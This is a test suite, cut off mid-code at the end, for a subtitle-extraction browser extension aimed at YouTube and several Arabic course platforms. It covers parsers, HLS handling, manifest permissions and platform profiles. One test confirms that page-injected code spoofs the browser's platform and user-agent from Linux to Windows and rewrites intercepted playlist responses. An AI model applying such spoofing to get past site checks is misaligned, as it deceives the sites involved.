/**
 * tests/run_tests.mjs — مجموعة اختبارات حقيقية تُنفَّذ بـ: node tests/run_tests.mjs
 * تغطي: التنسيقات، التصنيف وHLS، خط الأنابيب، ملفات المنصات، مصفوفة النماذج،
 * سلامة manifest وبنية الملفات، وتزامن الثوابت بين السكربتات.
 */

import { readFileSync, existsSync, readdirSync, statSync } from 'node:fs';
import { execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import path from 'node:path';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');

let passed = 0;
const failures = [];
const pending = [];

function test(name, fn) {
  const pass = () => {
    passed++;
    console.log('  ok -', name);
  };
  const fail = (e) => {
    failures.push({ name, error: e });
    console.log('  FAIL -', name, '→', e.message);
  };
  try {
    const res = fn();
    if (res && typeof res.then === 'function') {
      const p = res.then(pass, fail);
      pending.push(p);
      return p;
    }
    pass();
  } catch (e) {
    fail(e);
  }
}

function eq(actual, expected, label = '') {
  if (actual !== expected) throw new Error(`${label} متوقع ${JSON.stringify(expected)} لكن وجد ${JSON.stringify(actual)}`);
}
function ok(cond, label = '') {
  if (!cond) throw new Error(label || 'الشرط غير متحقق');
}

/* ================================================================
 * 1) التنسيقات (core/format.js)
 * ================================================================ */
console.log('\n[1] core/format.js');
const fmt = await import(path.join(ROOT, 'core/format.js'));

const VTT_SAMPLE = `WEBVTT

NOTE هذا تعليق يجب تجاهله

STYLE
::cue { color: red }

id-1
00:00:01.000 --> 00:00:03.500 align:start line:0%
مرحبا بكم في <c.highlight>الدرس</c> الأول
&amp; رموز &quot;مقصوصة&quot;

00:04.000 --> 00:06.000
<v محمد>السلام عليكم <00:00:05.000>ورحمة الله
`;

const zipm = await import(path.join(ROOT, "core/zip.js"));
const libm = await import(path.join(ROOT, "core/library.js"));
const ibnm = await import(path.join(ROOT, "core/ibn.js"));
test("edge: BOM/CRLF/خردة HTML/علامات اتجاه خفية لا تكسر المحلّل ولا تلوّث النص", () => {
  eq(fmt.parseSubtitle("", "").length, 0);
  eq(fmt.parseSubtitle("<html><body>Not found</body></html>", "").length, 0);
  eq(fmt.parseSubtitle("WEBVTT\r\n\r\n00:00:01.000 --> 00:00:02.000\r\nسطر\r\n", "").length, 1);
  const c = fmt.parseSubtitle("WEBVTT\n\n00:00:01.000 --> 00:00:02.000\n\u202Bمرحبا\u202C\u200B\n", "");
  eq(c[0].text, "مرحبا");
});
test("formats: TXT+وقت و JSON و CSV صحيحة (BOM، اقتباس، امتداد)", () => {
  const cues = [{ start: 1.5, end: 3, text: 'مرحبا "بكم"\nسطر ثانٍ' }, { start: 65, end: 70, text: 'x, y' }];
  eq(fmt.cuesToTxtTimed(cues), '[00:01] مرحبا "بكم" سطر ثانٍ\n[01:05] x, y\n');
  const j = JSON.parse(fmt.cuesToJson(cues)); eq(j.length, 2); eq(j[0].start, 1.5);
  const csv = fmt.cuesToCsv(cues); eq(csv.charCodeAt(0), 0xFEFF); eq(csv.split('\r\n')[1], '1.500,3.000,"مرحبا ""بكم"" سطر ثانٍ"');
  eq(fmt.extForFormat('txtt'), 'txt'); eq(fmt.extForFormat('json'), 'json'); eq(fmt.extForFormat('weird'), 'srt'); eq(fmt.extForFormat('ass'), 'ass');
  // ASS: ترويسة صحيحة + توقيت centiseconds + تحويل الأقواس وأسطر متعددة
  const ass = fmt.cuesToAss([{ start: 1.5, end: 3, text: 'مرحبا\n{بكم}' }], 'درس');
  ok(/^\[Script Info\]/.test(ass));
  ok(ass.includes('[V4+ Styles]') && ass.includes('[Events]'));
  ok(ass.includes('Dialogue: 0,0:00:01.50,0:00:03.00,Default,,0,0,0,,مرحبا\\N(بكم)'), ass.split('\n').pop());
  ok(!/[{}]/.test(ass.split('[Events]')[1]));
  // دمج ثنائي اللغة: حدود الأزمنة من المسارين
  const bi = fmt.mergeBilingual(
    [{ start: 0, end: 2, text: 'أ1' }, { start: 2, end: 4, text: 'أ2' }],
    [{ start: 1, end: 3, text: 'b1' }],
  );
  eq(JSON.stringify(bi), JSON.stringify([
    { start: 0, end: 1, text: 'أ1' },
    { start: 1, end: 2, text: 'أ1\nb1' },
    { start: 2, end: 3, text: 'أ2\nb1' },
    { start: 3, end: 4, text: 'أ2' },
  ]));
  eq(fmt.mergeBilingual([], [{ start: 0, end: 1, text: 'x' }]).length, 1);
});
test("zip: crc32 and makeZip archive", () => {
  eq(zipm.crc32(new TextEncoder().encode("123456789")), 0xCBF43926);
  const z = zipm.makeZip([{ name: "a/ب.md", text: "مرحبا" }]);
  eq(z[0], 0x50); eq(z[1], 0x4b);
});

test("library: dedupeEntries and libToZipFiles", () => {
  const E = (t, v, a) => ({ title: t, course: "c", videoId: v, addedAt: a, lines: ["5\tx"] });
  eq(libm.dedupeEntries([E("t", "a", 1), E("t", "a", 2), E("u", "b", 3)]).length, 2);
  eq(libm.libToZipFiles([E("t", "a", 1), E("u", "b", 3)]).map((f) => f.name).join("|"), "c/01 - t.md|c/02 - u.md");
});

await test("ibn: retryAsync retries transient errors and stops on terminal", async () => {
  let retryN = 0, retryM = 0;
  const retryR = await ibnm.retryAsync(async () => { retryN++; if (retryN < 3) throw new Error("timeout"); return "ok"; }, { sleep: async () => {} });
  await ibnm.retryAsync(async () => { retryM++; return { error: "لا توجد ترجمة" }; }, { shouldRetry: (x) => ibnm.isTransientError(x.error), sleep: async () => {} });
  eq(retryR, "ok"); eq(retryN, 3); eq(retryM, 1);
  eq(ibnm.etaSeconds(1000, 2, 10, 21000), 80);
});

const grp = await import(path.join(ROOT, "core/group.js"));
test("group: 60 مرشّحًا لنفس فيديو يوتيوب → مجموعة واحدة، والأفضل ترجمة بجسم", () => {
  const c = [];
  for (let i = 0; i < 60; i++) c.push({ id: "t" + i, url: "https://www.youtube.com/api/timedtext?v=JeCtjbdAabI&lang=" + (i % 2 ? "ar" : "en") + "&fmt=vtt&n=" + i, kind: "subtitle", hasBody: i === 7, source: "net" });
  c.push({ id: "e", url: "https://www.youtube.com/embed/JeCtjbdAabI?origin=x", kind: "media", source: "dom" });
  const g = grp.groupCandidates(c);
  eq(g.videos.length, 1); eq(g.videos[0].count, 61); eq(g.videos[0].primary.id, "t7");
});
test("group: كورس بـ 40 درسًا مختلفًا → 40 مجموعة (لا دمج خاطئ)، وملفات الوسائط وحدها في others", () => {
  const c = [];
  for (let i = 0; i < 40; i++) c.push({ id: "s" + i, url: "https://www.youtube.com/api/timedtext?v=" + String(i).padStart(11, "a") + "&lang=ar", kind: "subtitle" });
  c.push({ id: "m", url: "https://cdn.x.com/a/b/lesson1.mp4", kind: "media", source: "dom" });
  const g = grp.groupCandidates(c);
  eq(g.videos.length, 40); eq(g.others.length, 1);
});
test("group: صيغ ولغات نفس الملف تتجمّع، وفيديوهان على نفس المسار بمعرّفين مختلفين لا يتجمّعان", () => {
  eq(grp.videoKey("https://a.com/lessons/12/captions.ar.vtt?x=1"), grp.videoKey("https://a.com/lessons/12/captions.en.srt"));
  eq(grp.videoKey("https://a.com/lessons/12/captions.vtt") === grp.videoKey("https://a.com/lessons/13/captions.vtt"), false);
  eq(grp.videoKey("https://player.vimeo.com/video/123456789?h=abc"), "vimeo:123456789");
  eq(grp.videoKey("https://iframe.mediadelivery.net/embed/123/0a1b2c3d-1111-2222-3333-444455556666"), "bunny:0a1b2c3d-1111-2222-3333-444455556666");
});
test("group: العنوان = عنوان الصفحة عند فيديو واحد وإلا وصف بالمعرّف", () => {
  const g = grp.groupCandidates([{ id: "a", url: "https://www.youtube.com/watch?v=AAAAAAAAAAA", kind: "subtitle" }]).videos[0];
  eq(grp.groupTitle(g, { pageTitle: "اتزان 1", single: true }), "اتزان 1");
  eq(grp.groupTitle(g, { pageTitle: "اتزان 1", single: false }).startsWith("YouTube"), true);
});
test("dedupeRolling: يزيل تكرار ترجمات YouTube التلقائية ويبقي التكرار الحقيقي", () => {
  const vtt = "WEBVTT\n\n00:00:00.000 --> 00:00:03.000\nا ب ج د هـ\n\n00:00:03.000 --> 00:00:03.010\nا ب ج د هـ\n\n00:00:03.010 --> 00:00:06.000\nا ب ج د هـ\nو ز ح ط ي\n\n00:00:06.000 --> 00:00:06.010\nو ز ح ط ي\n\n00:00:06.010 --> 00:00:09.000\nو ز ح ط ي\nك ل م ن س";
  const c = fmt.parseVtt(vtt);
  eq(c.map((x) => x.text).join("|"), "ا ب ج د هـ|و ز ح ط ي|ك ل م ن س");
  eq(fmt.cuesToTxt(c).trim().split("\n").length, 3);
  const far = fmt.parseVtt("WEBVTT\n\n00:00:00.000 --> 00:00:02.000\nده بيروح من ده\n\n00:00:05.000 --> 00:00:07.000\nده بيروح من ده وده");
  eq(far.length, 2); eq(far[1].text, "ده بيروح من ده وده");
});
test("chunkText: يقسم عند الأسطر ولا يفقد نصًا ولا يتجاوز الحد", () => {
  const t = ("سطر ".repeat(30) + "\n").repeat(40);
  const p = fmt.chunkText(t, 500);
  if (p.length < 2 || Math.max(...p.map((x) => x.length)) > 500) throw new Error("size");
  if (p.join("\n").replace(/\s/g, "") !== t.replace(/\s/g, "")) throw new Error("lost");
  eq(fmt.chunkText("abc", 0).length, 1);
});

test('parseVtt: يتجاهل NOTE/STYLE ويقرأ المؤقتات ويفك الوسوم المضمّنة', () => {
  const cues = fmt.parseVtt(VTT_SAMPLE);
  eq(cues.length, 2, 'عدد المؤقتات');
  eq(cues[0].start, 1);
  eq(cues[0].end, 3.5);
  eq(cues[0].text, 'مرحبا بكم في الدرس الأول\n& رموز "مقصوصة"');
  eq(cues[1].start, 4, 'صيغة mm:ss.mms');
  ok(!cues[1].text.includes('<'), 'لا وسوم متبقية');
  ok(cues[1].text.includes('ورحمة الله'));
});

test('parseSrt: أرقام وفواصل عربية واحتمال أخطاء', () => {
  const srt = `1
00:00:00,500 --> 00:00:02,000
سطر أول

2
00:00:02,100 --> 00:00:02,000
نهاية قبل البداية (مرفوض)

3
00:00:03,000 --> 00:00:05,000
سطر ثانٍ
`;
  const cues = fmt.parseSrt(srt);
  eq(cues.length, 2, 'المؤقت المقلوب يُهمل');
  eq(cues[0].start, 0.5);
});

test('parseSubtitle: يفرق عبر التلميح', () => {
  eq(fmt.parseSubtitle('WEBVTT\n\n00:00:01.000 --> 00:00:02.000\nx').length, 1);
  eq(fmt.parseSubtitle('1\n00:00:01,000 --> 00:00:02,000\nx', 'a.vtt').length, 1);
});

test('cuesToSrt/cuesToVtt: صيغ الطوابع الصحيحة', () => {
  const cues = [{ start: 3661.5, end: 3662.25, text: 'اختبار' }];
  const srt = fmt.cuesToSrt(cues);
  ok(srt.includes('01:01:01,500 --> 01:01:02,250'), srt);
  const vtt = fmt.cuesToVtt(cues);
  ok(vtt.startsWith('WEBVTT'), 'ترويسة VTT');
  ok(vtt.includes('01:01:01.500 --> 01:01:02.250'), vtt);
});

test('cuesToTxt: إسقاط التكرار المتتالي', () => {
  const cues = [
    { start: 0, end: 1, text: 'نفس السطر' },
    { start: 1, end: 2, text: 'نفس السطر' },
    { start: 2, end: 3, text: 'سطر جديد' },
  ];
  eq(fmt.cuesToTxt(cues).trim(), 'نفس السطر\nسطر جديد');
});

test('mergeCues: فرز وإزالة تطابق تام', () => {
  const a = [{ start: 2, end: 3, text: 'ب' }, { start: 5, end: 6, text: 'ج' }];
  const b = [{ start: 0, end: 1, text: 'أ' }, { start: 2, end: 3, text: 'ب' }];
  const merged = fmt.mergeCues([a, b]);
  eq(merged.length, 3);
  eq(merged[0].text, 'أ');
});

test('parseTimestampMap: الترتيبان وحساب الإزاحة', () => {
  eq(fmt.parseTimestampMap('LOCAL:00:00:00.000,MPEGTS:900000'), 10);
  eq(fmt.parseTimestampMap('MPEGTS:1800000,LOCAL:00:00:10.000'), 10);
  eq(fmt.parseTimestampMap(null), null);
});

test('applyTimestampMap: يزيح ولا يسمح بقيم سالبة', () => {
  const cues = fmt.applyTimestampMap([{ start: 5, end: 6, text: 'x' }], 10);
  eq(cues[0].start, 15);
  const clamped = fmt.applyTimestampMap([{ start: 1, end: 2, text: 'x' }], -5);
  eq(clamped[0].start, 0);
});

test('fromSeconds: لا حالة 1000ms بعد التقريب', () => {
  eq(fmt.cuesToSrt([{ start: 0.9996, end: 1.0004, text: 'x' }]).split('\n')[1], '00:00:01,000 --> 00:00:01,000');
  eq(fmt.cuesToSrt([{ start: 3599.9995, end: 3600.0004, text: 'x' }]).split('\n')[1], '01:00:00,000 --> 01:00:00,000');
});

test('formatDuration', () => {
  eq(fmt.formatDuration(3725), '1:02:05');
  eq(fmt.formatDuration(65), '1:05');
});

/* ================================================================
 * 2) التصنيف وHLS (core/classify.js)
 * ================================================================ */
console.log('\n[2] core/classify.js');
const cls = await import(path.join(ROOT, 'core/classify.js'));

test('urlKind: الامتدادات وأنواع المحتوى', () => {
  eq(cls.urlKind('https://x.com/a/master.m3u8?tok=1'), 'hls');
  eq(cls.urlKind('https://x.com/a/sub.vtt'), 'subtitle');
  eq(cls.urlKind('https://x.com/a/sub.srt'), 'subtitle');
  eq(cls.urlKind('https://x.com/a/video.mp4'), 'media');
  eq(cls.urlKind('https://x.com/a/api.json'), 'json');
  eq(cls.urlKind('https://x.com/a/x', 'application/vnd.apple.mpegurl'), 'hls');
  eq(cls.urlKind('https://x.com/a/x', 'text/vtt'), 'subtitle');
  eq(cls.urlKind('https://x.com/a/x', 'video/mp4'), 'media');
});

test('urlKind: يستبعد العناوين الحساسة', () => {
  eq(cls.urlKind('https://x.com/wp-login.php?x=1'), 'sensitive');
  eq(cls.urlKind('https://x.com/checkout/order'), 'sensitive');
  ok(cls.isSensitiveUrl('https://x.com/oauth/token'));
});

test('toWindowsUA: يستبدل رمز المنصة ويحافظ على إصدار Chrome', () => {
  const linux = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
  const win = cls.toWindowsUA(linux);
  ok(win.includes('(Windows NT 10.0; Win64; x64)'), win);
  ok(win.includes('Chrome/131.0.0.0'), 'الإصدار محفوظ');
  ok(!win.includes('Linux'), 'لا أثر لـ Linux');
  eq(cls.toWindowsUA(''), '');
});

test('parseM3u8: قائمة رئيسية بمسارات ترجمة وصوت', () => {
  const master = `#EXTM3U
#EXT-X-STREAM-INF:BANDWIDTH=2500000,RESOLUTION=1280x720,SUBTITLES="subs"
720p.m3u8
#EXT-X-STREAM-INF:BANDWIDTH=1000000,RESOLUTION=640x360
360p.m3u8
#EXT-X-MEDIA:TYPE=SUBTITLES,GROUP-ID="subs",NAME="Arabic",LANGUAGE="ar",DEFAULT=YES,URI="subs/ar.m3u8"
#EXT-X-MEDIA:TYPE=AUDIO,GROUP-ID="aud",NAME="English",LANGUAGE="en",URI="aud/en.m3u8"
`;
  const m = cls.parseM3u8(master, 'https://cdn.example.com/video/master.m3u8');
  eq(m.type, 'master');
  eq(m.variants.length, 2);
  eq(m.variants[0].uri, 'https://cdn.example.com/video/720p.m3u8', 'حل المسار النسبي');
  eq(m.variants[0].resolution, '1280x720');
  eq(m.subtitleTracks.length, 1);
  eq(m.subtitleTracks[0].lang, 'ar');
  eq(m.subtitleTracks[0].uri, 'https://cdn.example.com/video/subs/ar.m3u8');
  eq(m.audioTracks.length, 1);
});

test('parseM3u8: قائمة تشغيل بمقاطع وخريطة زمن وتشفير', () => {
  const media = `#EXTM3U
#EXT-X-TARGETDURATION:6
#EXT-X-VERSION:3
#EXT-X-TIMESTAMP-MAP=LOCAL:00:00:00.000,MPEGTS:900000
#EXTINF:5.76,
seg001.vtt
#EXTINF:5.76,
seg002.vtt
#EXT-X-ENDLIST
`;
  const m = cls.parseM3u8(media, 'https://cdn.example.com/sub/index.m3u8');
  eq(m.type, 'media');
  eq(m.segments.length, 2);
  eq(m.segments[0].uri, 'https://cdn.example.com/sub/seg001.vtt');
  eq(m.drm, null);
  ok(m.timestampMapRaw.includes('MPEGTS:900000'));

  const enc = cls.parseM3u8(media.replace('#EXT-X-VERSION:3', '#EXT-X-KEY:METHOD=AES-128,URI="k"\n#EXT-X-VERSION:3'), 'https://x/y.m3u8');
  eq(enc.drm, 'aes-128');
  const drm = cls.parseM3u8(media.replace('#EXT-X-VERSION:3', '#EXT-X-KEY:METHOD=SAMPLE-AES,URI="k"\n#EXT-X-VERSION:3'), 'https://x/y.m3u8');
  eq(drm.drm, 'drm');
});

test('parseM3u8: يرفض الملفات غير الصالحة', () => {
  let threw = false;
  try { cls.parseM3u8('<html>لا</html>', 'https://x/'); } catch { threw = true; }
  ok(threw);
});

test('dashIsProtected + arabicRatio + isTextual', () => {
  ok(cls.dashIsProtected('<MPD><ContentProtection schemeIdUri="urn:wv">x</ContentProtection></MPD>'));
  ok(!cls.dashIsProtected('<MPD></MPD>'));
  ok(cls.arabicRatio('درس عربي كامل') > 0.9);
  ok(cls.arabicRatio('english text only') === 0);
  ok(cls.isTextual('https://x/a.m3u8'));
  ok(!cls.isTextual('https://x/a.mp4', 'video/mp4'));
});

/* ================================================================
 * 3) خط الأنابيب (core/pipeline.js)
 * ================================================================ */
console.log('\n[3] core/pipeline.js');
const pipe = await import(path.join(ROOT, 'core/pipeline.js'));

await test('أول مستوى ناجح يفوز والبقية لا تُنفَّذ', async () => {
  const calls = [];
  const p = pipe.createPipeline([
    { id: 'a', label: 'A', run: async () => { calls.push('a'); return null; } },
    { id: 'b', label: 'B', run: async () => { calls.push('b'); return { cues: [{ start: 0, end: 1, text: 'x' }] }; } },
    { id: 'c', label: 'C', run: async () => { calls.push('c'); return { cues: [] }; } },
  ]);
  const res = await p.run({});
  eq(res.source, 'b');
  eq(res.cues.length, 1);
  eq(calls.join(','), 'a,b');
  eq(res.trace.length, 2);
});

await test('الأخطاء تُلتقط ولا توقف السلسلة', async () => {
  const p = pipe.createPipeline([
    { id: 'boom', label: 'ينفجر', run: async () => { throw new Error('انفجار'); } },
    { id: 'ok', label: 'ينجح', run: async () => ({ cues: [{ start: 0, end: 1, text: 'y' }] }) },
  ]);
  const res = await p.run({});
  eq(res.source, 'ok');
  ok(res.trace[0].error.includes('انفجار'));
});

await test('فشل الكل → نتيجة فارغة وأثر كامل', async () => {
  const p = pipe.createPipeline([{ id: 'x', label: 'X', run: async () => null }]);
  const res = await p.run({});
  eq(res.cues.length, 0);
  eq(res.source, null);
  eq(res.trace.length, 1);
});

test('createPipeline يرفض مصفوفة فارغة', () => {
  let threw = false;
  try { pipe.createPipeline([]); } catch { threw = true; }
  ok(threw);
});

await test('onLevel hook يُستدعى لكل مستوى', async () => {
  const seen = [];
  const p = pipe.createPipeline([
    { id: 'a', label: 'A', run: async () => null },
    { id: 'b', label: 'B', run: async () => ({ cues: [{ start: 0, end: 1, text: 'z' }] }) },
  ]);
  await p.run({}, { onLevel: (entry) => seen.push(entry.id + ':' + entry.ok) });
  eq(seen.join(','), 'a:false,b:true');
});

const { MATCH_PATTERNS, PLATFORM_DOMAINS, PAGE_EVENTS, isSupportedPageUrl } = await import(path.join(ROOT, 'core/constants.js'));

/* ================================================================
 * 4) ملفات المنصات (core/profiles.js)
 * ================================================================ */
console.log('\n[4] core/profiles.js');
const prof = await import(path.join(ROOT, 'core/profiles.js'));

test('التحقق البنيوي يمر على كل المنصات الثماني وMATCH_PATTERNS', () => {
  ok(prof.validateProfiles());
  for (const d of PLATFORM_DOMAINS) {
    const p = prof.getProfileForUrl('https://' + d + '/lesson/1');
    ok(p && p.domains.includes(d), 'ملف تعريف مفقود للمنصة: ' + d);
    ok(MATCH_PATTERNS.includes(`*://${d}/*`) && MATCH_PATTERNS.includes(`*://*.${d}/*`), 'نمط مفقود: ' + d);
  }
});

test('getProfileForUrl: نطاقات وwww ونطاقات فرعية', () => {
  eq(prof.getProfileForUrl('https://ahmed-elgohary.com/course/1').id, 'ahmed-elgohary');
  eq(prof.getProfileForUrl('https://www.ibnalazhar.com/lessons/x').id, 'ibnalazhar');
  eq(prof.getProfileForUrl('https://cdn.roshdylab.com/x').id, 'roshdylab');
  eq(prof.getProfileForUrl('https://faresaamer.com/my-courses/1').id, 'faresaamer');
  eq(prof.getProfileForUrl('https://evil-ibnalazhar.com/'), null, 'نطاق مشابه لا يُقبل');
  eq(prof.getProfileForUrl('https://google.com/'), null);
  eq(prof.getProfileForUrl('ليس رابطًا'), null);
});

/* ================================================================
 * 5) مصفوفة النماذج (core/models.js)
 * ================================================================ */
console.log('\n[5] core/models.js');
const models = await import(path.join(ROOT, 'core/models.js'));

test('ar → large-v3 (accurate) و large-v3-turbo (fast)', () => {
  eq(models.suggestModel('ar', 'accurate', 15).model, 'large-v3');
  eq(models.suggestModel('ar', 'fast', 15).model, 'large-v3-turbo');
});

test('en → نفس المنطق مع مبرر مختلف', () => {
  const r = models.suggestModel('en', 'fast', 15);
  eq(r.model, 'large-v3-turbo');
  ok(r.rationale.length > 10);
});

test('لغة مجهولة → auto، وذاكرة ضعيفة → تنزيل درجة', () => {
  eq(models.suggestModel('fr', 'accurate', 15).lang, 'auto');
  eq(models.suggestModel('ar', 'accurate', 8).model, 'medium');
  eq(models.suggestModel('ar', 'accurate', 4).model, 'small');
  ok(models.suggestModel('ar', 'accurate', 8).downgraded);
});

test('Prompt عربي مخصص وإنجليزي مخصص', () => {
  ok(models.INITIAL_PROMPTS.ar.includes('الإملاء العربي'));
  ok(models.INITIAL_PROMPTS.en.includes('educational lecture'));
});

/* ================================================================
 * 6) سلامة manifest وبنية المشروع
 * ================================================================ */
console.log('\n[6] manifest وبنية الملفات');

const manifest = JSON.parse(readFileSync(path.join(ROOT, 'manifest.json'), 'utf8'));

test('MV3 وصلاحيات دنيا', () => {
  eq(manifest.manifest_version, 3);
  const allowed = new Set(['storage', 'downloads', 'declarativeNetRequest', 'scripting']);
  for (const p of manifest.permissions) ok(allowed.has(p), 'صلاحية غير متوقعة: ' + p);
  eq(manifest.permissions.length, 4, 'أربع صلاحيات فقط (scripting لقراءة لوحة النص في تبويب خلفي)');
});

test('host_permissions تدعم المواقع العامة http/https', () => {
  eq(JSON.stringify(manifest.host_permissions), JSON.stringify(['http://*/*', 'https://*/*']));
});

test('content_scripts: دعم عام http/https + YouTube embed/watch + MAIN + document_start + all_frames', () => {
  eq(manifest.content_scripts.length, 6);
  const ytm = manifest.content_scripts.filter((c) => c.matches.every((m) => m.includes('youtube')));
  eq(ytm.length, 3);
  ok(ytm.every((c) => c.matches.every((m) => (m.endsWith('/embed/*') || m.endsWith('/watch*') || m.endsWith('/shorts/*') || m.endsWith('/playlist*')))), 'YouTube: embed و watch و shorts و playlist فقط');
  const [mainW, isolated] = manifest.content_scripts;
  eq(mainW.world, 'MAIN');
  eq(mainW.run_at, 'document_start');
  eq(mainW.all_frames, true);
  eq(isolated.run_at, 'document_start');
  eq(JSON.stringify(mainW.matches), JSON.stringify(['http://*/*', 'https://*/*']));
  eq(JSON.stringify(isolated.matches), JSON.stringify(['http://*/*', 'https://*/*']));
});

test('الملفات المُشار إليها والوحدات المقسّمة موجودة فعلاً', () => {
  const files = [
    manifest.background.service_worker,
    ...manifest.content_scripts.flatMap((cs) => cs.js),
    'content/compat_force.js',
    manifest.action.default_popup,
    manifest.options_page,
    ...Object.values(manifest.icons),
    'ui/shared/base.css', 'ui/shared/dom.js', 'ui/shared/theme.js', 'ui/shared/runtime.js', 'ui/shared/candidates.js',
    'ui/panel/panel.html', 'ui/panel/panel.css', 'ui/panel/panel.js', 'ui/panel/state.js', 'ui/panel/candidates_view.js', 'ui/panel/result_view.js', 'ui/panel/player_controls_view.js', 'ui/panel/batch_view.js', 'ui/panel/transcript_viewer.js', 'ui/panel/probe_view.js',
    'ui/popup/popup.css', 'ui/popup/popup.js',
    'ui/options/options.html', 'ui/options/options.css', 'ui/options/options.js', 'ui/options/options_sites.js', 'ui/options/options_library.js', 'ui/options/options_video.js',
    'colab/Whisper_T4_Subtitles.ipynb', 'colab/Whisper_Audio_To_Subtitles.ipynb',
    'background/rules_engine.js', 'background/sniffer_store.js', 'background/jobs.js', 'background/http_client.js', 'background/keepalive.js', 'background/tab_wait.js', 'background/colab_handoff.js', 'background/extraction_levels.js', 'background/panel_ports.js', 'background/tab_injector.js',
    'background/handlers/capture.js', 'background/handlers/extraction.js', 'background/handlers/player.js', 'background/handlers/batch.js',
    'core/constants.js', 'core/classify.js', 'core/format.js', 'core/pipeline.js', 'core/profiles.js', 'core/models.js',
  ];
  for (const f of files) ok(existsSync(path.join(ROOT, f)), 'ملف مفقود: ' + f);
});

test('web_accessible_resources تسمح بحقن اللوحة في صفحات الويب العامة (http/https)', () => {
  for (const war of manifest.web_accessible_resources) {
    eq(JSON.stringify(war.matches), JSON.stringify(['http://*/*', 'https://*/*']));
  }
});

test('الأيقونات مولّدة وغير فارغة', () => {
  for (const p of Object.values(manifest.icons)) {
    const full = path.join(ROOT, p);
    ok(existsSync(full), 'أيقونة مفقودة: ' + p);
    ok(statSync(full).size > 300, 'أيقونة شبه فارغة: ' + p);
  }
});

/* ================================================================
 * 7) تزامن الثوابت بين السكربتات
 * ================================================================ */
console.log('\n[7] تزامن الثوابت');
const mainWorldSrc = readFileSync(path.join(ROOT, 'content/main_world.js'), 'utf8');
const contentMainSrc = readFileSync(path.join(ROOT, 'content/content_main.js'), 'utf8');
const swSrc = readFileSync(path.join(ROOT, 'background/service_worker.js'), 'utf8');

test('أسماء أحداث الصفحة متطابقة بين العالمين وconstants', () => {
  ok(mainWorldSrc.includes(`'${PAGE_EVENTS.NET}'`), 'main_world لا يعرف حدث NET');
  ok(mainWorldSrc.includes(`'${PAGE_EVENTS.EME}'`));
  ok(mainWorldSrc.includes(`'${PAGE_EVENTS.TOGGLE}'`));
  ok(contentMainSrc.includes(`'${PAGE_EVENTS.NET}'`));
  ok(contentMainSrc.includes(`'${PAGE_EVENTS.EME}'`));
  ok(contentMainSrc.includes(`'${PAGE_EVENTS.TOGGLE}'`));
});

test('فلتر الامتدادات متزامن بين main_world وclassify', () => {
  for (const ext of ['m3u8', 'mpd', 'vtt', 'srt', 'ass', 'ssa', 'ttml', 'dfxp', 'mp4', 'm4v', 'webm', 'mkv', 'mov', 'mp3', 'm4a', 'aac', 'wav', 'ogg', 'json']) {
    ok(mainWorldSrc.includes(ext), `main_world ينقصه امتداد ${ext}`);
  }
});

test('main_world لا يستخدم أي chrome.* API', () => {
  ok(!/chrome\.\w/.test(mainWorldSrc), 'عالم MAIN لا يجب أن يلمس chrome.*');
});

await test('main_world: التمويه على Linux وتثبيت HLS مع حفظ response.url', async () => {
  const vm = await import('node:vm');
  const events = [];
  const navProto = { userAgent: 'Mozilla/5.0 (X11; Linux x86_64) Chrome/136.0.0.0', platform: 'Linux x86_64', vendor: 'x', userAgentData: { brands: [], mobile: false, platform: 'Linux', getHighEntropyValues: async () => ({ platform: 'Linux', architecture: 'arm' }) } };
  const nav = Object.create(navProto);
  const storeLs = { subex_compat: '1', subex_hls_q: '720' };
  const master = '#EXTM3U\n#EXT-X-STREAM-INF:AVERAGE-BANDWIDTH=500000,BANDWIDTH=3000000,RESOLUTION=1920x1080\n1080p/a.m3u8\n#EXT-X-STREAM-INF:BANDWIDTH=1500000,RESOLUTION=1280x720\n720p/a.m3u8\n';
  const win = {
    location: { hostname: 'elabakra.example', href: 'https://elabakra.example/lesson' },
    navigator: nav,
    localStorage: { getItem: (k) => storeLs[k] ?? null, setItem: (k, v) => { storeLs[k] = String(v); }, removeItem: (k) => delete storeLs[k] },
    CustomEvent: class { constructor(t, o) { this.type = t; this.detail = o.detail; } },
    dispatchEvent: (e) => events.push(e),
    addEventListener: () => {},
    history: { pushState: () => {}, replaceState: () => {} },
    Response: class { constructor(body, init) { this._body = body; this.status = init.status; this.url = ''; } text() { return Promise.resolve(this._body); } },
    fetch: async (url) => ({ status: 200, url, statusText: 'OK', headers: { get: (k) => (k === 'content-type' ? 'application/vnd.apple.mpegurl' : null) }, clone() { return this; }, text: async () => master }),
    XMLHttpRequest: function MockXHR() {},
    TextDecoder,
  };
  win.XMLHttpRequest.prototype = { open() {}, send() {} };
  win.window = win;
  vm.createContext(win);
  vm.runInContext(mainWorldSrc, win);
  eq(nav.platform, 'Win32', 'يجب أن يصير platform = Win32');
  eq((await nav.userAgentData.getHighEntropyValues(['platform'])).platform, 'Windows');
  const pinnedRes = await win.fetch('https://elabakra.example/master.m3u8');
  const pinnedBody = await pinnedRes.text();
  ok(pinnedBody.includes('720p/a.m3u8') && !pinnedBody.includes('1080p/a.m3u8'), 'يثبت 720p من fetch');
  eq(pinnedRes.url, 'https://elabakra.example/master.m3u8', 'يحافظ على response.url بعد التثبيت');
});

test('لا eval ولا كود خارجي في كل وحدات الخلفية', () => {
  const bgFiles = listJs(path.join(ROOT, 'background'));
  ok(bgFiles.length >= 10);
  for (const f of bgFiles) {
    const src = readFileSync(f, 'utf8');
    ok(!/\beval\s*\(/.test(src), 'eval ممنوع في ' + f);
    ok(!/https?:\/\/(?!colab\.research\.google\.com)[^"']*\.(js|html)/.test(src), 'كود خارجي في ' + f);
  }
});

/* ================================================================
 * 8) فحص نحوي لكل ملفات JS (ESM عبر stdin)
 * ================================================================ */
console.log('\n[8] فحص نحوي شامل');
function listJs(dir) {
  const out = [];
  for (const e of readdirSync(dir, { withFileTypes: true })) {
    if (e.name === 'node_modules' || e.name === '.git') continue;
    const full = path.join(dir, e.name);
    if (e.isDirectory()) out.push(...listJs(full));
    else if (e.name.endsWith('.js')) out.push(full);
  }
  return out;
}

test('كل ملفات JS سليمة نحوياً', () => {
  const files = listJs(ROOT).filter((f) => !f.includes(path.join('tests')));
  ok(files.length >= 15, 'عدد الملفات غير متوقع: ' + files.length);
  for (const f of files) {
    try {
      execFileSync('node', ['--input-type=module', '--check'], { input: readFileSync(f, 'utf8'), stdio: ['pipe', 'pipe', 'pipe'] });
    } catch (e) {
